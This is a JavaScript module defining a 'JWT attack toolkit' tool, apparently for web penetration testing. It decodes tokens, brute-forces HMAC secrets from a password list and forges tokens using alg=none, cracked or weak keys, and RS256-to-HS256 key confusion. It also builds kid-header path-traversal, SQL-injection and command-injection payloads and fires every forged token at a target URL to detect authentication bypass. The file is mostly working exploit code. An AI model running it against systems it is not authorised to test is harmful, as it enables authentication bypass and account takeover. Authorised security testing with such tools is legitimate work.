import crypto from "node:crypto";
import { defineTool } from "../registry.js";
import { DEFAULT_UA, headerValue, httpRequest } from "../lib/http.js";
import { PASSWORDS } from "../lib/wordlists.js";
import { bodyHash, previewBody, similarity } from "../lib/web.js";
import { base64UrlDecode, base64UrlEncode, errMessage, toInt, truncate, unique } from "../lib/util.js";

function splitToken(token) {
  const parts = String(token || "").trim().replace(/^Bearer\s+/i, "").split(".");
  if (parts.length !== 3) throw new Error("token must be a three-part JWT (header.payload.signature)");
  let header, payload;
  try {
    header = JSON.parse(base64UrlDecode(parts[0]).toString("utf8"));
    payload = JSON.parse(base64UrlDecode(parts[1]).toString("utf8"));
  } catch (e) {
    throw new Error(`JWT is not valid JSON in header/payload: ${errMessage(e)}`);
  }
  return { header, payload, signingInput: `${parts[0]}.${parts[1]}`, signature: parts[2], raw: parts.join(".") };
}

function hmacAlg(alg) {
  const a = String(alg || "").toUpperCase();
  if (a === "HS256") return "sha256";
  if (a === "HS384") return "sha384";
  if (a === "HS512") return "sha512";
  return null;
}

function signHs(alg, signingInput, secret) {
  const h = hmacAlg(alg);
  if (!h) throw new Error(`unsupported HMAC alg ${alg}`);
  return crypto.createHmac(h, secret).update(signingInput).digest("base64url");
}

function forge(header, payload, signer) {
  const h = base64UrlEncode(JSON.stringify(header));
  const p = base64UrlEncode(JSON.stringify(payload));
  const input = `${h}.${p}`;
  const sig = signer ? signer(input) : "";
  return `${input}.${sig}`;
}

function analyzeClaims(p) {
  const now = Math.floor(Date.now() / 1000);
  const out = { claims: p, issues: [], timestamps: {} };
  for (const k of ["iat", "nbf", "exp", "auth_time"]) {
    if (typeof p[k] === "number") {
      out.timestamps[k] = { epoch: p[k], iso: new Date(p[k] * 1000).toISOString() };
    }
  }
  if (typeof p.exp === "number") {
    out.timestamps.exp.seconds_remaining = p.exp - now;
    if (p.exp < now) out.issues.push({ severity: "info", issue: `Token is expired (exp ${new Date(p.exp * 1000).toISOString()})` });
    else if (p.exp - now > 60 * 60 * 24 * 30) out.issues.push({ severity: "low", issue: `Token lifetime is very long (${Math.round((p.exp - now) / 86400)} days remaining)` });
  } else {
    out.issues.push({ severity: "medium", issue: "No exp claim — token never expires" });
  }
  if (typeof p.nbf === "number" && p.nbf > now + 60) out.issues.push({ severity: "info", issue: "Token not valid yet (nbf in the future)" });
  for (const k of Object.keys(p)) {
    if (/pass(word|wd)?$|^pwd$|secret|credit|ssn|social|card/i.test(k)) out.issues.push({ severity: "medium", issue: `Sensitive-looking claim present in payload: ${k}` });
    if (/^(role|roles|admin|isAdmin|is_admin|group|groups|scope|scopes|permissions|authorities|privileges?)$/i.test(k)) out.issues.push({ severity: "info", issue: `Authorization claim in payload: ${k}=${truncate(JSON.stringify(p[k]), 120)}` });
  }
  return out;
}

async function requestWithToken(url, token, { headerName = "Authorization", prefix = "Bearer ", method = "GET", headers = {}, timeoutMs = 10000, send = true } = {}) {
  const h = { "User-Agent": DEFAULT_UA, Accept: "*/*", ...headers };
  if (send && token) h[headerName] = prefix ? `${prefix}${token}` : token;
  try {
    const res = await httpRequest(url, { method, headers: h, followRedirects: false, timeoutMs, maxBytes: 300000 });
    return { ok: true, status: res.status, bytes: res.bytes, hash: bodyHash(res.body), preview: previewBody(res, 240), location: headerValue(res.headers, "location"), body: res.body };
  } catch (e) {
    return { ok: false, error: errMessage(e), status: 0 };
  }
}

defineTool({
  id: "jwt_attack",
  label: "JWT attack toolkit",
  group: "web",
  brief: "Decode/analyze JWTs, crack HMAC secrets, forge alg=none, HS256 with cracked secret, RS256->HS256 confusion and kid injection, then test forged tokens against a URL.",
  description:
    "Comprehensive JSON Web Token testing. Decodes header/payload/claims and flags issues (missing exp, alg none, sensitive claims, jku/jwk/x5u/x5c headers, long lifetimes). Cracks HS256/HS384/HS512 secrets against the built-in password list, custom wordlist and optional known secret. Then, when a URL is supplied, actively tests forgery: alg=none tokens (empty, '=', stripped), HS256 re-signing with the cracked secret (or empty/weak keys), claim overrides merged into the payload, RS256->HS256 algorithm-confusion using a supplied public key (PEM), and kid path-traversal / SQLi / command-injection bypass tokens against /dev/null-key HMAC. Each forged token is compared against an unauthenticated request and the original token so public endpoints are not falsely flagged.",
  parameters: {
    type: "object",
    properties: {
      token: { type: "string", description: "JWT to analyze (with or without 'Bearer ' prefix)" },
      url: { type: "string", description: "Protected endpoint URL to test forged tokens against (optional, enables active tests)" },
      header_name: { type: "string", description: "Header carrying the token (default Authorization)" },
      prefix: { type: "string", description: "Value prefix before the token, e.g. 'Bearer ' (default 'Bearer ')" },
      method: { type: "string", description: "HTTP method for protected endpoint tests (default GET)" },
      headers: { type: "object", description: "Extra headers for protected endpoint tests" },
      secret: { type: "string", description: "Optional known/candidate secret to verify instead of only cracking" },
      wordlist: { type: "string", description: "Optional extra secrets (comma/newline separated)" },
      claims: { type: "string", description: "Optional JSON object of claims to merge into forged payloads, e.g. {\"role\":\"admin\"}" },
      public_key: { type: "string", description: "Optional RSA public key PEM for RS256->HS256 confusion test" },
      test_forgery: { type: "boolean", description: "Run active forged-token tests when url is supplied (default true)" },
      test_kid: { type: "boolean", description: "Run kid path-traversal/SQLi/command-injection bypass tests when url is supplied (default true)" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 10000, max 25000)" },
    },
    required: ["token"],
  },
  timeoutMs: 120000,
  async execute(args) {
    const parsed = splitToken(args.token);
    const { header, payload, signingInput } = parsed;
    const alg = String(header.alg || "none");
    const timeoutMs = toInt(args.timeout_ms, 10000, 2000, 25000);
    const headerName = String(args.header_name || "Authorization");
    const prefix = args.prefix == null ? "Bearer " : String(args.prefix);
    const method = String(args.method || "GET").toUpperCase();
    const extraHeaders = args.headers && typeof args.headers === "object" ? args.headers : {};
    const reqOpts = { headerName, prefix, method, headers: extraHeaders, timeoutMs };
    const findings = [];
    const headerOut = { alg: header.alg, typ: header.typ, kid: header.kid, jku: header.jku, jwk: header.jwk ? "(embedded JWK)" : undefined, x5u: header.x5u, x5c: header.x5c ? "(cert chain present)" : undefined, crit: header.crit, raw: header };
    const claimAnalysis = analyzeClaims(payload);
    findings.push(...claimAnalysis.issues);
    if (String(header.alg || "").toLowerCase() === "none") findings.push({ severity: "high", issue: "Token header uses alg=none" });
    if (header.jku || header.jwk || header.x5u) findings.push({ severity: "high", issue: `Token header references attacker-influenced key material (${["jku", "jwk", "x5u"].filter((k) => header[k]).join(", ")}) — key injection / SSRF surface` });
    if (header.kid) findings.push({ severity: "low", issue: `kid header present (${truncate(String(header.kid), 80)}) — test path traversal / SQLi / command injection if the server resolves keys by kid` });
    if (/^(HS256|HS384|HS512)$/i.test(alg) && !args.secret && !args.wordlist) findings.push({ severity: "info", issue: `Symmetric ${alg} token — secret can be cracked offline (run with wordlist for a bigger dictionary)` });
    const out = {
      token_summary: { alg, header: headerOut, claim_analysis: claimAnalysis },
      header,
      payload,
      signature_bytes: Math.floor((parsed.signature || "").length * 3 / 4),
    };
    // ---- HMAC cracking ----
    const candidates = unique([
      ...(args.secret ? [String(args.secret)] : []),
      ...(typeof args.wordlist === "string" ? args.wordlist.split(/[\r\n,]+/).map((s) => s.trim()).filter(Boolean) : []),
      ...PASSWORDS,
      "", "secret", "secretkey", "jwtsecret", "jwt_secret", "supersecret", "your-256-bit-secret", "changeme", "password", "123456", "admin", "key", "private", "jwt",
    ]).slice(0, 5000);
    const hmac = hmacAlg(alg);
    let cracked = null;
    let tried = 0;
    if (hmac) {
      for (const candidate of candidates) {
        tried++;
        const sig = crypto.createHmac(hmac, candidate).update(signingInput).digest("base64url");
        const a = Buffer.from(sig);
        const b = Buffer.from(parsed.signature || "");
        if (a.length === b.length && crypto.timingSafeEqual(a, b)) {
          cracked = candidate;
          break;
        }
      }
      out.secret_crack = { attempted: tried, cracked: cracked != null ? true : false, secret: cracked ?? undefined };
      if (cracked != null) {
        findings.push({ severity: cracked.length < 12 ? "critical" : "high", issue: `HMAC secret cracked: "${cracked.length > 60 ? cracked.slice(0, 60) + "…" : cracked}" (length ${cracked.length}) — tokens can be forged` });
      }
    } else {
      out.secret_crack = { skipped: `alg ${alg} is not HMAC; offline secret cracking not applicable` };
    }
    // ---- Passive forged token generation ----
    let claimOverrides = {};
    if (typeof args.claims === "string" && args.claims.trim()) {
      try {
        const c = JSON.parse(args.claims);
        if (c && typeof c === "object" && !Array.isArray(c)) claimOverrides = c;
      } catch (e) {
        throw new Error(`claims must be a JSON object: ${errMessage(e)}`);
      }
    }
    const noneTokens = [
      { label: "alg none, empty signature", token: forge({ ...header, alg: "none" }, { ...payload, ...claimOverrides }, null) },
      { label: "alg None (mixed case)", token: forge({ ...header, alg: "None" }, { ...payload, ...claimOverrides }, null) },
      { label: "alg none with trailing dot-only signature", token: forge({ ...header, alg: "none" }, { ...payload, ...claimOverrides }, null).replace(/\.$/, ".") + "" },
    ];
    out.forged_tokens = { alg_none: noneTokens.map((t) => ({ label: t.label, token: t.token })) };
    const active = args.url && args.test_forgery !== false;
    if (!active) {
      out.forgery_tests = { skipped: args.url ? "test_forgery=false" : "no url provided — passive analysis only" };
      return { ...out, findings, verdict_summary: buildVerdict(findings, cracked) };
    }
    // ---- Active tests ----
    const unauth = await requestWithToken(args.url, null, { ...reqOpts, send: false });
    const original = await requestWithToken(args.url, parsed.raw, reqOpts);
    out.target = {
      url: args.url,
      unauthenticated: unauth.ok ? { status: unauth.status, bytes: unauth.bytes, preview: unauth.preview } : { error: unauth.error },
      original_token: original.ok ? { status: original.status, bytes: original.bytes, preview: original.preview } : { error: original.error },
      endpoint_requires_auth: unauth.ok && original.ok ? !(unauth.status === original.status && unauth.hash === original.hash) : undefined,
    };
    const publicEndpoint = unauth.ok && original.ok && unauth.status === original.status && bodySimilarity(unauth, original) > 0.98;
    if (publicEndpoint) out.target.note = "unauthenticated and authenticated responses look identical — endpoint may be public; forged-token acceptance is hard to distinguish";
    const tests = [];
    const evalToken = async (label, token, extra = {}) => {
      const r = await requestWithToken(args.url, token, reqOpts);
      if (!r.ok) {
        tests.push({ test: label, error: r.error });
        return;
      }
      const simUnauth = unauth.ok ? similarity(unauth.body, r.body) : 0;
      const sameAsUnauth = unauth.ok && r.status === unauth.status && r.hash === unauth.hash;
      const changedFromUnauth = unauth.ok && (!sameAsUnauth || Math.abs(simUnauth - 1) > 0.02);
      const simOriginal = original.ok ? similarity(original.body, r.body) : 0;
      const looksPublic = publicEndpoint;
      const accepted = r.status >= 200 && r.status < 300 && changedFromUnauth && !looksPublic;
      const entry = { test: label, status: r.status, bytes: r.bytes, location: r.location, changed_from_unauthenticated: changedFromUnauth, similarity_to_unauthenticated: simUnauth, similarity_to_original: original.ok ? simOriginal : undefined, preview: r.preview, ...extra };
      tests.push(entry);
      if (accepted) {
        findings.push({ severity: "critical", issue: `${label} accepted by ${args.url} (HTTP ${r.status}, ${r.bytes} bytes)`, test: label, evidence: r.preview, ...extra });
      }
      return entry;
    };
    if (!publicEndpoint) {
      for (const t of noneTokens) await evalToken(t.label, t.token);
      if (hmac) {
        const signingSecrets = [];
        if (cracked != null) signingSecrets.push({ label: "cracked secret", secret: cracked });
        if (args.secret) signingSecrets.push({ label: "supplied secret", secret: String(args.secret) });
        for (const s of signingSecrets) {
          const forgedToken = forge(header, { ...payload, ...claimOverrides }, (input) => signHs(alg, input, s.secret));
          out.forged_tokens[`hs_${s.label.replace(/\s+/g, "_")}`] = forgedToken;
          await evalToken(`${alg} re-signed with ${s.label} + claim overrides`, forgedToken, { secret_source: s.label });
        }
        // Empty / common weak key tests only if cracking failed
        if (cracked == null) {
          for (const weak of ["", "secret", "password"]) {
            const tok = forge(header, { ...payload, ...claimOverrides }, (input) => signHs(alg, input, weak));
            await evalToken(`${alg} signed with weak key "${weak || "(empty)"}"`, tok);
          }
        }
        // Strip signature
        await evalToken("original token with stripped signature", `${parsed.signingInput}.`);
        // Claim override without signature
        if (Object.keys(claimOverrides).length) {
          await evalToken("modified claims with original signature", `${base64UrlEncode(JSON.stringify(header))}.${base64UrlEncode(JSON.stringify({ ...payload, ...claimOverrides }))}.${parsed.signature}`);
        }
      }
      // RS256 -> HS256 confusion
      if (args.public_key && /^RS(256|384|512)$/i.test(alg)) {
        const hsAlg = alg.replace(/^RS/i, "HS");
        const forgedToken = forge({ ...header, alg: hsAlg }, { ...payload, ...claimOverrides }, (input) => signHs(hsAlg, input, String(args.public_key)));
        await evalToken(`${alg} -> ${hsAlg} confusion signed with public key`, forgedToken);
      }
      // kid injection
      if (args.test_kid !== false) {
        const baseAlg = hmac ? alg : "HS256";
        const kidPayloads = [
          { label: "kid path traversal (/dev/null, empty key)", kid: "../../../../../../../../dev/null", secret: "" },
          { label: "kid path traversal (../dev/null, 'null')", kid: "..\\..\\..\\..\\..\\..\\..\\..\\dev\\null", secret: "" },
          { label: "kid SQLi auth bypass", kid: "nonexistent' UNION SELECT 'secret'-- -", secret: "secret" },
          { label: "kid SQLi auth bypass (empty key)", kid: "x' UNION SELECT ''-- -", secret: "" },
          { label: "kid command injection", kid: "|/bin/echo secret", secret: "secret\n" },
        ];
        for (const kp of kidPayloads) {
          const tok = forge({ ...header, alg: baseAlg, kid: kp.kid }, { ...payload, ...claimOverrides }, (input) => signHs(baseAlg, input, kp.secret));
          await evalToken(kp.label, tok);
        }
      }
    }
    out.forgery_tests = { ran: tests.length, tests };
    return { ...out, findings, verdict_summary: buildVerdict(findings, cracked) };
  },
});

function bodySimilarity(a, b) {
  return similarity(a.body || "", b.body || "");
}

function buildVerdict(findings, cracked) {
  const sev = new Set(findings.map((f) => f.severity));
  if (sev.has("critical")) return "critical_jwt_vulnerability_detected";
  if (sev.has("high")) return cracked != null ? "weak_secret_and_high_risk_findings" : "high_risk_findings";
  if (cracked != null) return "weak_secret_cracked";
  if (sev.has("medium")) return "issues_found";
  return "no_critical_findings";
}
